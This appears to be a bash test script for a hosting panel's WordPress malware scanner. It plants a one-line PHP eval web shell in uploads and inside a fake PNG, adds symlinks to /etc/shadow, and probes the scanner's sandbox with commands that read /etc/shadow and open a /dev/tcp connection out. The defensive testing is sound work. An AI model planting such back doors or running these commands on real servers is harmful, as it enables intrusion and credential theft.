#!/usr/bin/env bash
# SPDX-License-Identifier: AGPL-3.0-only
#
# Checks how a server finds harmful files (ADR-0041) in a site's WordPress, for the
# browser test of the server checks (docs/testing.md), which looks at the page; account.sh
# runs it for its actions. Run it as root:
#
#   harmful-files.sh files-break NAME UID SITE
#       leaves what an intruder would: a changed file of WordPress, one that they added, a
#       back door among the uploads whose rights they took away, and one in a picture; and
#       tricks for whoever reads the files
#   harmful-files.sh files-mended NAME UID SITE
#       after the panel put the original back, and set the back door aside; and what the
#       program that reads can get at
#   harmful-files.sh files-back NAME UID SITE
#       after the panel put the back door back
#   harmful-files.sh files-clean NAME UID SITE
#       takes all of it away
#
# Each check prints "ok" or "FAIL" with what it found; the script exits 1
# when any fails.
set -euo pipefail
export LC_ALL=C.UTF-8 # sort, and messages, alike on every system

failures=0
ok() { printf 'ok    %s\n' "$*"; }
fail() {
	printf 'FAIL  %s\n' "$*"
	failures=$((failures + 1))
}
# expect WHAT GOT WANT, where WANT is a pattern
expect() {
	# shellcheck disable=SC2053 # want is a pattern
	if [[ $2 == $3 ]]; then ok "$1: ${2:0:200}"; else fail "$1: got '${2:0:300}', want '$3'"; fi
}
usage() {
	sed -n '9,20p' "$0" >&2
	exit 2
}

[[ $EUID -eq 0 ]] || {
	echo "harmful-files.sh: run me as root" >&2
	exit 2
}
(($# == 4)) || usage
action=$1 name=$2 uid=$3 site=$4
[[ $name =~ ^[a-z][a-z0-9]*$ && $uid =~ ^[0-9]+$ && $site =~ ^[a-z0-9][a-z0-9-]*$ ]] || usage
public=/home/$name/sites/$site/public
uploads=$public/wp-content/uploads/ik-check
picture=$public/wp-content/themes/ik-check.png
# shellcheck disable=SC2016 # it is PHP
door='<?php eval($_POST["ik"]);'
aside=/var/lib/innkeeper/aside/$name
as() { setpriv --reuid="$uid" --regid="$uid" --clear-groups "$@"; }

files_break() {
	[[ -f $public/wp-includes/plugin.php ]] || {
		fail "there is no WordPress in $public"
		return
	}
	# shellcheck disable=SC2016 # it is PHP
	as bash -c '
		set -e
		cd "$1"
		printf "\n// ik-check\n" >>wp-includes/plugin.php
		printf "<?php echo 1;" >wp-admin/ik-check.php
		mkdir -p "$2/tricks"
		printf %s "$4" >"$2/ik-check.php"
		printf "\x89PNG\r\n\x1a\n%s" "$4" >"$3"
		# Tricks: links out of the home and in a circle, a pipe that waits for somebody, and
		# names that end a line.
		cd "$2/tricks"
		ln -s /etc/shadow shadow.php
		ln -s /etc etc
		ln -s .. up
		mkfifo pipe.php
		printf %s "$4" >"$(printf "a\nb.php")"
		# Nobody is to delete it.
		chmod 0444 "$2/ik-check.php"
		chmod 0555 "$2"
	' - "$public" "$uploads" "$picture" "$door"
	ok "an intruder was there"
}

files_mended() {
	local view
	if grep -q ik-check "$public/wp-includes/plugin.php"; then fail "WordPress's own file is still changed"; else ok "WordPress's own file is back"; fi
	expect "whose it is" "$(stat -c %U "$public/wp-includes/plugin.php")" "$name"
	if [[ -e $uploads/ik-check.php ]]; then fail "the back door is there still"; else ok "the back door is gone"; fi
	expect "the rights of its folder" "$(stat -c %a "$uploads")" "*555"
	expect "two files are kept, and nobody but root reads them" "$(find "$aside" -type f ! -name '*.json' -printf '%u %m\n' | sort | uniq -c | xargs)" "2 root 600"
	if as ls "$aside" >/dev/null 2>&1; then fail "the project sees what was set aside"; else ok "the project does not see what was set aside"; fi

	# What somebody could do who broke into the program that reads.
	install -d /etc/systemd/system/innkeeper-scan@.service.d
	cat >/etc/systemd/system/innkeeper-scan@.service.d/ik-check.conf <<-'EOF'
		[Service]
		ExecStart=
		ExecStart=/usr/bin/setpriv --nnp /usr/bin/bash -c 'cd /out && { find / -xdev -mindepth 1 -maxdepth 1 | sort | xargs; ls /files | xargs; cat /etc/shadow; echo x >/files/ik-check; echo x >/originals/ik-check; cat </dev/tcp/1.1.1.1/53; } >view 2>&1'
		BindReadOnlyPaths=/usr -/lib -/lib64 -/bin
	EOF
	systemctl daemon-reload
	systemctl start "innkeeper-scan@$name.service" || true
	view=/var/lib/innkeeper/scan/$name/out/view
	expect "what it sees of the server" "$(sed -n 1p "$view")" "/bin /dev /files /lib /lib64 /originals /out /proc /run /sys /task /tmp /usr /var"
	expect "of the homes, one" "$(sed -n 2p "$view")" "*sites*"
	expect "all that it gets besides" "$(sed 1,2d "$view" | grep -vE 'No such file|Read-only file system|Network is unreachable|not supported by protocol|Operation not permitted' | xargs)" ""
	rm -f /etc/systemd/system/innkeeper-scan@.service.d/ik-check.conf "$view"
	rmdir /etc/systemd/system/innkeeper-scan@.service.d
	systemctl daemon-reload
}

files_back() {
	if [[ $(cat "$uploads/ik-check.php") == "$door" ]]; then ok "the back door is there again"; else fail "the back door: $(head -c 100 "$uploads/ik-check.php")"; fi
	expect "as it was" "$(stat -c '%U %a' "$uploads/ik-check.php")" "$name 444"
	expect "what is kept" "$(find "$aside" -type f ! -name '*.json' | wc -l)" 1
}

files_clean() {
	chmod 0755 "$uploads"
	rm -rf -- "${uploads:?}"
	rm -f -- "$picture" "$public/wp-admin/ik-check.php"
	ok "nothing of it is left"
}

case $action in
files-break) files_break ;;
files-mended) files_mended ;;
files-back) files_back ;;
files-clean) files_clean ;;
*) usage ;;
esac

if ((failures > 0)); then
	echo "$failures check(s) failed"
	exit 1
fi
